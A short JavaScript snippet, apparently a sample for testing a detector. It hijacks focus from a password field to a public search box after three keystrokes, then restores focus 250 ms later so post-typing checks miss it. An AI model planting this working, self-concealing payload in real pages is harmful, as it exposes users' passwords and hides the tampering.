// Focus theft that hides itself: after the third key in the password field the focus jumps to
// the public search box; 250 ms after the last key it is put back on the password field, so a focus
// check made after typing sees nothing wrong. Only focus-change events seen during typing catch it.
(function () {
  var pass = document.getElementById('pass'), q = document.getElementById('q');
  var keys = 0, stolen = false, timer = null;
  function back() { if (stolen) { stolen = false; pass.focus(); } }
  pass.addEventListener('keydown', function () {
    keys += 1;
    if (keys === 3 && !stolen) { stolen = true; q.focus(); }
  });
  q.addEventListener('keydown', function () {
    if (timer) clearTimeout(timer);
    timer = setTimeout(back, 250);
  });
})();
